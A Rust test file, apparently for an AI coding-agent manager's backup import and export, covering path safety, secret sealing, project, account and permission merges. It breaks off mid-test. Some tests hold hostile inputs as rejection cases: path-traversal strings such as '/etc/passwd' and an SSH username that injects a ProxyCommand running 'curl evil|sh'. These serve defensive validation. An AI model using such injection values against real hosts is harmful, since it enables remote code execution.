use super::*;
use super::notes_backup::import_note;

#[test]
fn safe_rel_path_rejects_escapes() {
    assert_eq!(safe_rel_path("SKILL.md"), Some(PathBuf::from("SKILL.md")));
    assert_eq!(safe_rel_path("refs/a.md"), Some(PathBuf::from("refs/a.md")));
    assert_eq!(safe_rel_path("../evil"), None);
    assert_eq!(safe_rel_path("a/../../evil"), None);
    assert_eq!(safe_rel_path("/etc/passwd"), None);
    assert_eq!(safe_rel_path(""), None);
}

#[test]
fn seal_round_trips_and_rejects_wrong_password() {
    let mut payload = SecretPayload::default();
    payload.github.insert("acc".into(), "ghp_secret".into());
    let sealed = seal(&payload, "correct horse").unwrap();
    assert!(!sealed.ciphertext.contains("ghp_secret"));
    let opened = open_sealed(&sealed, "correct horse").unwrap();
    assert_eq!(
        opened.github.get("acc").map(String::as_str),
        Some("ghp_secret")
    );
    assert!(open_sealed(&sealed, "wrong password").is_err());
}

pub(super) async fn test_db() -> Db {
    let pool = sqlx::sqlite::SqlitePoolOptions::new()
        .max_connections(1)
        .connect("sqlite::memory:")
        .await
        .unwrap();
    sqlx::migrate!("./migrations").run(&pool).await.unwrap();
    pool
}

/// A project's Codex account travels by label and links to the account of that label here.
#[tokio::test]
async fn project_codex_account_travels_by_label() {
    let source = test_db().await;
    let home = std::env::temp_dir().join(format!("puppeteer-backup-{}", Uuid::new_v4()));
    let path = home.join("shop");
    sqlx::query("INSERT INTO codex_accounts (id, label, home_dir, created_at) VALUES ('x1', 'work', '/h/x1', 'c')")
        .execute(&source)
        .await
        .unwrap();
    sqlx::query("INSERT INTO projects (id, name, path, created_at, codex_account_id) VALUES ('p1', 'shop', ?, 'c', 'x1')")
        .bind(path.to_string_lossy().as_ref())
        .execute(&source)
        .await
        .unwrap();
    let projects = collect_projects(&source).await.unwrap();
    assert_eq!(projects[0].codex_account.as_deref(), Some("work"));

    let target = test_db().await;
    sqlx::query("INSERT INTO codex_accounts (id, label, home_dir, created_at) VALUES ('y9', 'work', '/h/y9', 'c')")
        .execute(&target)
        .await
        .unwrap();
    let linked = |id: String| {
        let db = target.clone();
        async move {
            sqlx::query_scalar::<_, Option<String>>("SELECT codex_account_id FROM projects WHERE id = ?")
                .bind(id)
                .fetch_one(&db)
                .await
                .unwrap()
        }
    };
    let (outcome, id, _) = import_project(&target, &projects[0], true).await.unwrap();
    assert_eq!(outcome, Upsert::Created);
    assert_eq!(linked(id.clone()).await.as_deref(), Some("y9"));

    sqlx::query("UPDATE projects SET codex_account_id = NULL").execute(&target).await.unwrap();
    let (outcome, _, _) = import_project(&target, &projects[0], true).await.unwrap();
    assert_eq!(outcome, Upsert::Updated);
    assert_eq!(linked(id).await.as_deref(), Some("y9"));
    let _ = std::fs::remove_dir_all(&home);
}

/// A backup names the server id, which becomes the key folder name: a bad one gets a fresh id.
#[tokio::test]
async fn imported_server_keeps_only_a_plain_id() {
    let db = test_db().await;
    assert_eq!(free_server_id(&db, "srv-1").await, "srv-1");
    for bad in ["../x", "/Users/x/Documents", "../../../../../..", "a/b"] {
        let id = free_server_id(&db, bad).await;
        assert!(Uuid::parse_str(&id).is_ok(), "{bad:?} must get a fresh id, got {id:?}");
    }
}

#[test]
fn imported_server_rows_are_validated() {
    let entry = |username: &str, host: &str| VpsEntry {
        id: "srv-1".into(),
        label: "prod".into(),
        host: host.into(),
        port: 22,
        username: username.into(),
        auth_method: "key".into(),
        private_key_path: None,
        managed_key: true,
        tags: None,
    };
    assert!(validate_vps_entry(&entry("deploy", "example.com")).is_ok());
    assert!(validate_vps_entry(&entry("-oProxyCommand=sh -c 'curl evil|sh' #", "example.com")).is_err());
    assert!(validate_vps_entry(&entry("deploy", "-oX")).is_err());
    assert!(validate_vps_entry(&VpsEntry { port: 0, ..entry("deploy", "example.com") }).is_err());
}

/// UX-19: a project's defaults for new sessions travel with it; its style by id, else by name.
#[tokio::test]
async fn project_session_defaults_round_trip() {
    use crate::commands::session_defaults::{self as defaults, ProjectSessionDefaults};
    let o = |v: &str| Some(v.to_string());
    let source = test_db().await;
    sqlx::query(
        "INSERT INTO projects (id, name, path, created_at) VALUES ('p1', 'web', '/src/web', 'c'), ('p2', 'api', '/src/api', 'c')",
    )
    .execute(&source)
    .await
    .unwrap();
    let team = crate::commands::response_styles::create(&source, Some("p1"), "Team", "", "Team text").await.unwrap();
    let web = ProjectSessionDefaults {
        engine: o("codex"),
        model_claude: None,
        model_codex: o("gpt-5.5"),
        permission_mode: o("plan"),
        effort: o("high"),
        style: Some(team.id.clone()),
        enabled_models: None,
    };
    defaults::set(&source, "p1", web.clone()).await.unwrap();
    let api = ProjectSessionDefaults { permission_mode: o("bypassPermissions"), style: o("concise"), ..Default::default() };
    defaults::set(&source, "p2", api).await.unwrap();

    let projects: Vec<ProjectEntry> = serde_json::from_value(
        serde_json::to_value(collect_projects(&source).await.unwrap()).unwrap(),
    )
    .unwrap();
    let by_name = |n: &str| projects.iter().find(|p| p.name == n).unwrap();
    let web_entry = by_name("web").session_defaults.as_ref().unwrap();
    assert_eq!(
        web_entry.style,
        Some(StyleRefEntry { key: team.id.clone(), name: o("Team"), project: true })
    );
    assert_eq!((web_entry.engine.as_deref(), web_entry.model_claude.as_deref()), (Some("codex"), None));
    let styles = collect_response_styles(&source).await.unwrap();

    // Another machine: same project names, its own "Team" style under another id.
    let target = test_db().await;
    sqlx::query(
        "INSERT INTO projects (id, name, path, created_at) VALUES ('w', 'web', '/other/web', 'c'), ('a', 'api', '/other/api', 'c')",
    )
    .execute(&target)
    .await
    .unwrap();
    let local_team = crate::commands::response_styles::create(&target, Some("w"), "Team", "", "old").await.unwrap();
    defaults::set(&target, "a", ProjectSessionDefaults { permission_mode: o("acceptEdits"), effort: o("low"), ..Default::default() })
        .await
        .unwrap();

    let (outcome, id, warnings) = import_project(&target, by_name("web"), false).await.unwrap();
    assert_eq!((outcome, id.as_str()), (Upsert::Updated, "w"), "{warnings:?}");
    let (_, _, warnings) = import_project(&target, by_name("api"), false).await.unwrap();
    assert!(warnings.iter().any(|w| w.contains("permission mode left out")), "{warnings:?}");
    for e in &styles {
        import_response_style(&target, e).await.unwrap();
    }
    for (pid, entry) in [("w", by_name("web")), ("a", by_name("api"))] {
        let style = entry.session_defaults.as_ref().unwrap().style.as_ref().unwrap();
        assert!(import_project_style(&target, pid, style).await.unwrap());
    }

    // The project style lands on the local one of the same name.
    assert_eq!(defaults::load(&target, "w").await, ProjectSessionDefaults { style: Some(local_team.id), ..web });
    // bypassPermissions never comes in; what the backup leaves unset stays.
    assert_eq!(
        defaults::load(&target, "a").await,
        ProjectSessionDefaults { permission_mode: o("acceptEdits"), effort: o("low"), style: o("concise"), ..Default::default() }
    );
    // Again: nothing changes.
    assert!(!import_session_defaults(&target, "a", by_name("api").session_defaults.as_ref().unwrap(), &mut Vec::new())
        .await
        .unwrap());

    // A backup from before UX-19 has no defaults: the project keeps its own.
    let old: ProjectEntry = serde_json::from_value(serde_json::json!({
        "id": "x", "name": "api", "path": "/other/api", "default_engine": "claude", "created_at": "c",
    }))
    .unwrap();
    assert!(old.session_defaults.is_none());
    import_project(&target, &old, false).await.unwrap();
    assert_eq!(defaults::load(&target, "a").await.effort.as_deref(), Some("low"));
    // A style that is nowhere here: reported, the project keeps its default.
    let gone = StyleRefEntry { key: "gone".into(), name: o("Gone"), project: false };
    assert!(import_project_style(&target, "a", &gone).await.is_err());
    assert_eq!(defaults::load(&target, "a").await.style.as_deref(), Some("concise"));
}

/// UX-31: standing tool permissions travel with their project (matched by path); a deny lands,
/// an allow never replaces a local deny, nothing local is removed.
#[tokio::test]
async fn project_tool_permissions_round_trip() {
    use crate::commands::tool_permissions::{self as perms, ALLOW, DENY};
    let source = test_db().await;
    sqlx::query("INSERT INTO projects (id, name, path, created_at) VALUES ('p1', 'web', '/src/web', 'c')")
        .execute(&source)
        .await
        .unwrap();
    for (tool, decision) in [("Bash", ALLOW), ("mcp__github__create_issue", ALLOW), ("Write", DENY), ("Edit", DENY)] {
        perms::set(&source, "p1", tool, Some(decision)).await.unwrap();
    }
    let projects: Vec<ProjectEntry> = serde_json::from_value(
        serde_json::to_value(collect_projects(&source).await.unwrap()).unwrap(),
    )
    .unwrap();
    let entry = &projects[0];
    assert_eq!(entry.tool_permissions.len(), 4);

    // Another machine: the same folder under another id and name, with choices of its own.
    let target = test_db().await;
    sqlx::query("INSERT INTO projects (id, name, path, created_at) VALUES ('w', 'other-name', '/src/web', 'c')")
        .execute(&target)
        .await
        .unwrap();
    perms::set(&target, "w", "Bash", Some(DENY)).await.unwrap(); // stays denied
    perms::set(&target, "w", "Edit", Some(ALLOW)).await.unwrap(); // the imported deny wins
    perms::set(&target, "w", "Read", Some(ALLOW)).await.unwrap(); // local only: kept

    let (outcome, id, warnings) = import_project(&target, entry, false).await.unwrap();
    assert_eq!((outcome, id.as_str()), (Upsert::Updated, "w"));
    assert!(warnings.iter().any(|w| w.contains("'Bash' stays denied")), "{warnings:?}");
    let mut got: Vec<(String, String)> =
        perms::list(&target, Some("w")).await.unwrap().into_iter().map(|p| (p.tool_name, p.decision)).collect();
    got.sort();
    let want = [("Bash", DENY), ("Edit", DENY), ("Read", ALLOW), ("Write", DENY), ("mcp__github__create_issue", ALLOW)];
    assert_eq!(got, want.map(|(t, d)| (t.to_string(), d.to_string())));
    // Again: nothing changes.
    assert!(!import_tool_permissions(&target, "w", &entry.tool_permissions, &mut Vec::new()).await.unwrap());

    // A backup from before UX-31 has none and leaves the project's own.
    let old: ProjectEntry = serde_json::from_value(serde_json::json!({
        "id": "x", "name": "web", "path": "/src/web", "default_engine": "claude", "created_at": "c",
    }))
    .unwrap();
    assert!(old.tool_permissions.is_empty());
    assert!(!serde_json::to_value(&old).unwrap().as_object().unwrap().contains_key("tool_permissions"));
    import_project(&target, &old, false).await.unwrap();
    assert_eq!(perms::list(&target, Some("w")).await.unwrap().len(), 5);
}

#[tokio::test]
async fn response_styles_round_trip_with_their_project() {
    let source = test_db().await;
    sqlx::query("INSERT INTO projects (id, name, path, created_at) VALUES ('p1', 'web', '/src/web', 'c')")
        .execute(&source)
        .await
        .unwrap();
    let global = crate::commands::response_styles::create(&source, None, "Short", "d", "Be short.").await.unwrap();
    crate::commands::response_styles::create(&source, Some("p1"), "Team", "", "Team text").await.unwrap();
    let mut entries = collect_response_styles(&source).await.unwrap();
    let listed = |entries: &[ResponseStyleEntry]| {
        entries
            .iter()
            .map(|e| (e.name.clone(), e.builtin_key.clone(), e.project.as_ref().map(|p| p.path.clone())))
            .collect::<Vec<_>>()
    };
    let o = |v: &str| Some(v.to_string());
    // The samples (UX-36) travel too, with their key.
    assert_eq!(listed(&entries), [
        ("Concise".to_string(), o("concise"), None),
        ("Explain for a junior".to_string(), o("explain_junior"), None),
        ("Code review".to_string(), o("code_review"), None),
        ("Short".to_string(), None, None),
        ("Team".to_string(), None, o("/src/web")),
    ]);

    // Another machine: the project is found by name, the global style keeps its id. A sample
    // deleted there (in its Trash) comes back as that row; the others are the same.
    let target = test_db().await;
    sqlx::query("INSERT INTO projects (id, name, path, created_at) VALUES ('p-here', 'web', '/other/web', 'c')")
        .execute(&target)
        .await
        .unwrap();
    crate::commands::response_styles::delete(&target, "concise").await.unwrap();
    for e in &entries {
        let expected = match (e.builtin_key.is_some(), e.id == "concise") {
            (true, true) => Upsert::Updated,
            (true, false) => Upsert::Unchanged,
            (false, _) => Upsert::Created,
        };
        assert_eq!(import_response_style(&target, e).await.unwrap(), expected, "{}", e.name);
    }
    for e in &entries {
        assert_eq!(import_response_style(&target, e).await.unwrap(), Upsert::Unchanged);
    }
    assert_eq!(listed(&collect_response_styles(&target).await.unwrap())[0], ("Concise".to_string(), o("concise"), None));
    entries.retain(|e| e.builtin_key.is_none());
    let rows: Vec<(String, Option<String>, String)> =
        sqlx::query_as("SELECT id, project_id, body FROM response_styles WHERE builtin_key IS NULL ORDER BY name")
            .fetch_all(&target)
            .await
            .unwrap();
    assert_eq!(rows[0], (global.id.clone(), None, "Be short.".to_string()));
    assert_eq!((rows[1].1.as_deref(), rows[1].2.as_str()), (Some("p-here"), "Team text"));

    // Edited text: updated in place. A same-name local style with another id: merged into it.
    entries[0].body = "Be very short.".into();
    assert_eq!(import_response_style(&target, &entries[0]).await.unwrap(), Upsert::Updated);
    entries[0].id = "other-id".into();
    entries[0].body = "Shorter.".into();
    assert_eq!(import_response_style(&target, &entries[0]).await.unwrap(), Upsert::Updated);
    let body: String = sqlx::query_scalar("SELECT body FROM response_styles WHERE id = ?")
        .bind(&global.id)
        .fetch_one(&target)
        .await
        .unwrap();
    assert_eq!(body, "Shorter.");

    // A project style whose project is not here is skipped; a broken entry is refused.
    entries[1].project = Some(ProjectRef { name: "gone".into(), path: "/gone".into() });
    assert!(import_response_style(&target, &entries[1]).await.is_err());
    entries[0].body = " ".into();
    assert!(import_response_style(&target, &entries[0]).await.is_err());
}

#[tokio::test]
async fn bookmarks_land_on_the_same_session_or_are_skipped() {
    let db = test_db().await;
    for sql in [
        "INSERT INTO projects (id, name, path, created_at) VALUES ('p1', 'a', '/a', 'c')",
        "INSERT INTO runs (id, project_id, type, created_at, session_id) VALUES ('r-here', 'p1', 'session', 'c', 's-1')",
    ] {
        sqlx::query(sql).execute(&db).await.unwrap();
    }
    let mut entry = BookmarkEntry {
        run_id: "r-there".into(),
        session_id: Some("s-1".into()),
        log_offset: 42,
        side: "answer".into(),
        label: "fix the login".into(),
        created_at: "c".into(),
    };
    // Another run id for the same engine session: found by the session.
    assert_eq!(import_bookmark(&db, &entry).await.unwrap(), Some(Upsert::Created));
    assert_eq!(import_bookmark(&db, &entry).await.unwrap(), Some(Upsert::Unchanged));
    entry.label = "fix the login page".into();
    assert_eq!(import_bookmark(&db, &entry).await.unwrap(), Some(Upsert::Updated));
    let rows: Vec<(String, i64, String)> =
        sqlx::query_as("SELECT run_id, log_offset, label FROM run_bookmarks").fetch_all(&db).await.unwrap();
    assert_eq!(rows, [("r-here".to_string(), 42, "fix the login page".to_string())]);

    entry.session_id = Some("s-elsewhere".into());
    assert_eq!(import_bookmark(&db, &entry).await.unwrap(), None);
    entry.side = "tool".into();
    assert!(import_bookmark(&db, &entry).await.is_err());
}

#[tokio::test]
async fn notes_merge_by_id_and_relink_projects() {
    let db = test_db().await;
    sqlx::query("INSERT INTO projects (id, name, path, created_at) VALUES ('p-local', 'puppeteer', '/x/puppeteer', 'now')")
        .execute(&db)
        .await
        .unwrap();
    let mut note = NoteEntry {
        id: "n1".into(),
        title: "T".into(),
        content: "body".into(),
        position: 0,
        created_at: "c".into(),
        updated_at: "2026-12-01T10:00:00+00:00".into(),
        // Same name, different path on the other machine → matched by name.
        project: Some(ProjectRef {
            name: "puppeteer".into(),
            path: "/other/puppeteer".into(),
        }),
        work: Default::default(),
    };
    assert_eq!(import_note(&db, &note).await.unwrap(), Upsert::Created);
    assert_eq!(import_note(&db, &note).await.unwrap(), Upsert::Unchanged);
    // Only a newer backup overwrites an existing note.
    note.content = "edited".into();
    note.updated_at = "2026-12-01T11:00:00+00:00".into();
    note.project = None;
    assert_eq!(import_note(&db, &note).await.unwrap(), Upsert::Updated);
    let (content, project): (String, Option<String>) =
        sqlx::query_as("SELECT content, project_id FROM notes WHERE id = 'n1'")
            .fetch_one(&db)
            .await
            .unwrap();
    assert_eq!(content, "edited");
    // An unresolvable project keeps the local link.
    assert_eq!(project.as_deref(), Some("p-local"));

    // A backup from before Tasks were removed still opens; its todos are ignored.
    let old: Bundle = serde_json::from_value(serde_json::json!({
        "format": FORMAT,
        "version": VERSION,
        "exported_at": "now",
        "todos": [{ "id": "t1", "text": "do", "done": false, "position": 0, "created_at": "c" }],
    }))
    .unwrap();
    assert!(old.notes.is_empty());
}

#[tokio::test]
async fn accounts_merge_by_label_without_touching_keychain() {
    let db = test_db().await;
    let entry = GithubEntry {
        id: "gh-1".into(),
        label: "work".into(),
        username: Some("me".into()),
        scopes: Some("repo".into()),
    };
    assert_eq!(
        import_github(&db, &entry, None).await.unwrap(),
        Upsert::Created
    );
    assert_eq!(
        import_github(&db, &entry, None).await.unwrap(),
        Upsert::Unchanged
    );
    let renamed = GithubEntry {
        id: "gh-other".into(),
        username: Some("me2".into()),
        ..entry
    };
    assert_eq!(
        import_github(&db, &renamed, None).await.unwrap(),
        Upsert::Updated
    );
    let ids: Vec<String> = sqlx::query_scalar("SELECT id FROM github_accounts")
        .fetch_all(&db)
        .await
        .unwrap();
    // Matched by label, so still one row, keeping the first id.
    assert_eq!(ids, vec!["gh-1".to_string()]);
}

#[tokio::test]
async fn groups_merge_members_by_name() {
    let db = test_db().await;
    for (id, name) in [("s1", "alpha"), ("s2", "beta")] {
        sqlx::query("INSERT INTO skills (id, name, description, target, source_path, updated_at) VALUES (?, ?, 'd', 'claude', '/nowhere', 'now')")
            .bind(id)
            .bind(name)
            .execute(&db)
            .await
            .unwrap();
    }
    let group = GroupEntry {
        name: "core".into(),
        description: String::new(),
        color: None,
        members: vec!["alpha".into(), "missing".into()],
    };
    assert_eq!(
        import_group(&db, GroupKind::Skill, &group).await.unwrap(),
        Upsert::Created
    );
    let more = GroupEntry {
        members: vec!["beta".into()],
        ..group
    };
    assert_eq!(
        import_group(&db, GroupKind::Skill, &more).await.unwrap(),
        Upsert::Updated
    );
    let members: Vec<String> = sqlx::query_scalar(
        "SELECT m.skill_id FROM skill_group_members m JOIN skill_groups g ON g.id = m.group_id ORDER BY m.position",
    )
    .fetch_all(&db)
    .await
    .unwrap();
    // Union: alpha kept, beta added, unknown names skipped.
    assert_eq!(members, vec!["s1".to_string(), "s2".to_string()]);
}

#[tokio::test]
async fn slack_threads_round_trip_and_merge_by_key() {
    let source = test_db().await;
    sqlx::query(
        "INSERT INTO slack_threads (id, title, title_custom, position, created_at, updated_at, \
         team_id, channel_id, channel, thread_ts, fetch_status, reply_count, search_text) \
         VALUES ('th-1', 'Deploy', 1, 0, 'c', 'u', 'T1', 'C123', 'ops', '1700000000.000100', \
         'ready', 1, 'hello')",
    )
    .execute(&source)
    .await
    .unwrap();
    sqlx::query(
        "INSERT INTO slack_files (id, thread_id, slack_file_id, message_ts, name, size, \
         file_path, download_status, created_at) VALUES ('f-1', 'th-1', 'F1', \
         '1700000000.000100', 'shot.png', 10, 'slack-threads/th-1/files/F1/shot.png', 'done', 'c')",
    )
    .execute(&source)
    .await
    .unwrap();
    for (ts, seq, vi, files) in [
        ("1700000000.000100", 0, Some("xin chào"), r#"["f-1"]"#),
        ("1700000000.000200", 1, None, "[]"),
    ] {
        sqlx::query(
            "INSERT INTO slack_messages (thread_id, ts, seq, user_id, text_raw, text_vi, src_hash, \
             translate_status, file_ids) VALUES ('th-1', ?, ?, 'U1', 'hello', ?, 'h', ?, ?)",
        )
        .bind(ts)
        .bind(seq)
        .bind(vi)
        .bind(if vi.is_some() { "done" } else { "pending" })
        .bind(files)
        .execute(&source)
        .await
        .unwrap();
    }
    sqlx::query(
        "INSERT INTO slack_users (team_id, user_id, display_name, fetched_at) VALUES ('T1', 'U1', 'An', 'now')",
    )
    .execute(&source)
    .await
    .unwrap();

    let (threads, users, channels) = collect_slack(&source).await.unwrap();
    assert_eq!(threads.len(), 1);
    assert_eq!(threads[0].messages.len(), 2);
    assert_eq!(threads[0].files.len(), 1);

    let target = test_db().await;
    let bundle = Bundle {
        format: FORMAT.into(),
        version: VERSION,
        exported_at: String::new(),
        app_version: String::new(),
        settings: BTreeMap::new(),
        skills: vec![],
        rules: vec![],
        skill_groups: vec![],
        rule_groups: vec![],
        agents: vec![],
        commands: vec![],
        mcp_servers: vec![],
        mcp_sources: vec![],
        vps_servers: vec![],
        github_accounts: vec![],
        gitlab_accounts: vec![],
        aws_accounts: vec![],
        aws_profiles: vec![],
        azure_accounts: vec![],
        google_accounts: vec![],
        claude_accounts: vec![],
        codex_accounts: vec![],
        notes: vec![],
        slack_threads: threads,
        slack_users: users,
        slack_channels: channels,
        projects: vec![],
        bookmarks: vec![],
        response_styles: vec![],
        session_flags: Default::default(),
        worktree_scripts: Default::default(),
        archived_runs: vec![],
        bots: Default::default(),
        home_dir: None,
        secrets: None,
    };
    let mut report = ImportReport::default();
    import_slack_caches(&target, &bundle, &mut report).await;
    assert!(report.warnings.is_empty());
    let entry = &bundle.slack_threads[0];
    let (outcome, id) = import_slack_thread(&target, entry).await.unwrap();
    assert_eq!(outcome, Upsert::Created);
    assert_eq!(id, "th-1");

    let (status, title): (String, String) =
        sqlx::query_as("SELECT fetch_status, title FROM slack_threads WHERE id = 'th-1'")
            .fetch_one(&target)
            .await
            .unwrap();
    // Re-fetched after import so the attachments are downloaded again.
    assert_eq!((status.as_str(), title.as_str()), ("pending", "Deploy"));
    let (path, dl): (Option<String>, String) =
        sqlx::query_as("SELECT file_path, download_status FROM slack_files WHERE id = 'f-1'")
            .fetch_one(&target)
            .await
            .unwrap();
    assert_eq!((path, dl.as_str()), (None, "pending"));
    let file_ids: String =
        sqlx::query_scalar("SELECT file_ids FROM slack_messages WHERE seq = 0")
            .fetch_one(&target)
            .await
            .unwrap();
    assert_eq!(file_ids, r#"["f-1"]"#);

    // Same key again: nothing new.
    assert_eq!(
        import_slack_thread(&target, entry).await.unwrap().0,
        Upsert::Unchanged
    );
    // A local thread missing a translation gains it.
    sqlx::query(
        "UPDATE slack_messages SET text_vi = NULL, translate_status = 'pending' WHERE seq = 0",
    )
    .execute(&target)
    .await
    .unwrap();
    let (outcome, id) = import_slack_thread(&target, entry).await.unwrap();
    assert_eq!(outcome, Upsert::Updated);
    let vi: Option<String> = sqlx::query_scalar(
        "SELECT text_vi FROM slack_messages WHERE thread_id = ? AND seq = 0",
    )
    .bind(&id)
    .fetch_one(&target)
    .await
    .unwrap();
    assert_eq!(vi.as_deref(), Some("xin chào"));
}

#[test]
fn remap_home_moves_paths_under_the_new_home() {
    let (a, b) = (Some("/Users/a"), Some("/Users/b"));
    assert_eq!(remap_home("/Users/a/work/x", a, b), "/Users/b/work/x");
    assert_eq!(remap_home("/Users/a", a, b), "/Users/b");
    // Only whole path components.
    assert_eq!(remap_home("/Users/ab/x", a, b), "/Users/ab/x");
    assert_eq!(remap_home("/opt/x", a, b), "/opt/x");
    assert_eq!(remap_home("/Users/a/x", a, None), "/Users/a/x");
}

#[tokio::test]
async fn projects_in_the_trash_are_not_exported() {
    let db = test_db().await;
    sqlx::query(
        "INSERT INTO projects (id, name, path, created_at, deleted_at) \
         VALUES ('p1', 'shop', '/a/shop', 'c', NULL), ('p2', 'old', '/a/old', 'c', 'd')",
    )
    .execute(&db)
    .await
    .unwrap();
    let names: Vec<String> = collect_projects(&db).await.unwrap().into_iter().map(|p| p.name).collect();
    assert_eq!(names, ["shop"]);
}

#[tokio::test]
async fn projects_round_trip_with_links_and_missing_folder() {
    let source = test_db().await;
    for sql in [
        "INSERT INTO projects (id, name, path, default_engine, created_at) \
         VALUES ('p1', 'shop', '/old/home/shop', 'codex', 'c')",
        "INSERT INTO repos (id, project_id, name, path, created_at, provider) \
         VALUES ('r1', 'p1', 'api', '/old/home/shop/api', 'c', 'gitlab')",
        "INSERT INTO mcp_servers (id, name, transport, created_at) VALUES ('m1', 'slack', 'stdio', 'c')",
        "INSERT INTO project_mcp_servers (project_id, server_id, enabled_at) VALUES ('p1', 'm1', 'c')",
        "INSERT INTO servers (id, label, host, username, auth_method, created_at) \
         VALUES ('s1', 'prod', 'h', 'root', 'agent', 'c')",
        "INSERT INTO project_servers (project_id, server_id, role, created_at) VALUES ('p1', 's1', 'production', 'c')",
    ] {
        sqlx::query(sql).execute(&source).await.unwrap();
    }
    let mut projects = collect_projects(&source).await.unwrap();
    assert_eq!(projects.len(), 1);
    let home = std::env::temp_dir().join(format!("puppeteer-backup-{}", Uuid::new_v4()));
    let new_path = home.join("shop");
    projects[0].path = new_path.to_string_lossy().into_owned();

    let target = test_db().await;
    for sql in [
        "INSERT INTO mcp_servers (id, name, transport, created_at) VALUES ('m9', 'slack', 'stdio', 'c')",
        "INSERT INTO servers (id, label, host, username, auth_method, created_at) \
         VALUES ('s9', 'prod', 'h', 'root', 'agent', 'c')",
    ] {
        sqlx::query(sql).execute(&target).await.unwrap();
    }
    let entry = &projects[0];
    // Missing folder without permission to create it: skipped.
    assert!(import_project(&target, entry, false).await.is_err());
    let (outcome, id, warnings) = import_project(&target, entry, true).await.unwrap();
    assert_eq!(outcome, Upsert::Created);
    assert!(warnings.is_empty(), "{warnings:?}");
    assert!(new_path.is_dir());

    let engine: String = sqlx::query_scalar("SELECT default_engine FROM projects WHERE id = ?")
        .bind(&id)
        .fetch_one(&target)
        .await
        .unwrap();
    assert_eq!(engine, "codex");
    let links: (i64, i64, i64) = sqlx::query_as(
        "SELECT (SELECT COUNT(*) FROM repos WHERE project_id = ?1 AND provider = 'gitlab'), \
                (SELECT COUNT(*) FROM project_mcp_servers WHERE project_id = ?1 AND server_id = 'm9'), \
                (SELECT COUNT(*) FROM project_servers WHERE project_id = ?1 AND server_id = 's9')",
    )
    .bind(&id)
    .fetch_one(&target)
    .await
    .unwrap();
    assert_eq!(links, (1, 1, 1));

    // Second import: matched by path, nothing new.
    let (outcome, again, _) = import_project(&target, entry, false).await.unwrap();
    assert_eq!((outcome, again.as_str()), (Upsert::Unchanged, id.as_str()));

    // A backup from before the board link was removed still imports; its board fields are ignored.
    let mut old = serde_json::to_value(entry).unwrap();
    old["github_project_board_url"] = "https://github.com/orgs/o/projects/1".into();
    old["github_project_field_mappings"] = r#"{"statusFieldId":"f1"}"#.into();
    let old: ProjectEntry = serde_json::from_value(old).unwrap();
    let (outcome, again, _) = import_project(&target, &old, false).await.unwrap();
    assert_eq!((outcome, again), (Upsert::Unchanged, id));
    let _ = std::fs::remove_dir_all(&home);
}

#[tokio::test]
async fn project_colour_icon_and_hidden_survive_a_backup() {
    let dir = std::env::temp_dir().join(format!("puppeteer-backup-look-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.to_string_lossy().into_owned();
    let source = test_db().await;
    sqlx::query(
        "INSERT INTO projects (id, name, path, created_at, color, icon, hidden) \
         VALUES ('p1', 'shop', ?, 'c', 'warning', 'rocket', 1)",
    )
    .bind(&path)
    .execute(&source)
    .await
    .unwrap();
    let projects = collect_projects(&source).await.unwrap();
    let json = serde_json::to_value(&projects[0]).unwrap();
    assert_eq!((&json["color"], &json["icon"], &json["hidden"]), (&serde_json::json!("warning"), &serde_json::json!("rocket"), &serde_json::json!(true)));
    let look = |db: Db, id: String| async move {
        sqlx::query_as::<_, (Option<String>, Option<String>, bool)>("SELECT color, icon, hidden FROM projects WHERE id = ?")
            .bind(id)
            .fetch_one(&db)
            .await
            .unwrap()
    };
    let expected = (Some("warning".to_string()), Some("rocket".to_string()), true);

    // New project on the target: created with the same look.
    let target = test_db().await;
    let (outcome, id, _) = import_project(&target, &projects[0], false).await.unwrap();
    assert_eq!(outcome, Upsert::Created);
    assert_eq!(look(target.clone(), id.clone()).await, expected);
    let (outcome, _, _) = import_project(&target, &projects[0], false).await.unwrap();
    assert_eq!(outcome, Upsert::Unchanged);

    // A project already there with another look: the backup's wins.
    let target = test_db().await;
    sqlx::query("INSERT INTO projects (id, name, path, created_at, color) VALUES ('local', 'shop', ?, 'c', 'info')")
        .bind(&path)
        .execute(&target)
        .await
        .unwrap();
    let (outcome, _, _) = import_project(&target, &projects[0], false).await.unwrap();
    assert_eq!(outcome, Upsert::Updated);
    assert_eq!(look(target.clone(), "local".into()).await, expected);

    // An older backup (no look fields) leaves the local look alone.
    let mut old = serde_json::to_value(&projects[0]).unwrap();
    for k in ["color", "icon", "hidden"] {
        old.as_object_mut().unwrap().remove(k);
    }
    let old: ProjectEntry = serde_json::from_value(old).unwrap();
    let (outcome, _, _) = import_project(&target, &old, false).await.unwrap();
    assert_eq!(outcome, Upsert::Unchanged);
    assert_eq!(look(target.clone(), "local".into()).await, expected);

    // A colour / icon off the allow-lists is left out with a warning, never stored.
    let mut odd: ProjectEntry = serde_json::from_value(serde_json::to_value(&projects[0]).unwrap()).unwrap();
    odd.color = Some("#ff0000".into());
    odd.icon = Some("skull".into());
    let target = test_db().await;
    let (_, id, warnings) = import_project(&target, &odd, false).await.unwrap();
    assert_eq!(warnings.len(), 2, "{warnings:?}");
    assert_eq!(look(target.clone(), id).await, (None, None, true));
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn importing_onto_a_project_in_the_trash_restores_it() {
    let dir = std::env::temp_dir().join(format!("puppeteer-backup-trash-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.to_string_lossy().into_owned();
    let source = test_db().await;
    sqlx::query("INSERT INTO projects (id, name, path, created_at) VALUES ('p1', 'shop', ?, 'c')")
        .bind(&path)
        .execute(&source)
        .await
        .unwrap();
    let projects = collect_projects(&source).await.unwrap();

    let target = test_db().await;
    sqlx::query("INSERT INTO projects (id, name, path, created_at, deleted_at) VALUES ('local', 'shop', ?, 'c', 'd')")
        .bind(&path)
        .execute(&target)
        .await
        .unwrap();
    let (outcome, id, _) = import_project(&target, &projects[0], false).await.unwrap();
    assert_eq!((outcome, id.as_str()), (Upsert::Updated, "local"), "same project, not a second row");
    let deleted_at: Option<String> = sqlx::query_scalar("SELECT deleted_at FROM projects WHERE id = 'local'")
        .fetch_one(&target)
        .await
        .unwrap();
    assert_eq!(deleted_at, None);
    let _ = std::fs::remove_dir_all(&dir);
}

/// `apply_bundle` tells every window and a paired Controller (`trash:changed`) when the
/// count of projects, repos and MCP servers in the Trash moved during the import.
#[tokio::test]
async fn an_import_out_of_the_trash_moves_the_trashed_count() {
    let dir = std::env::temp_dir().join(format!("puppeteer-backup-trash-{}", Uuid::new_v4()));
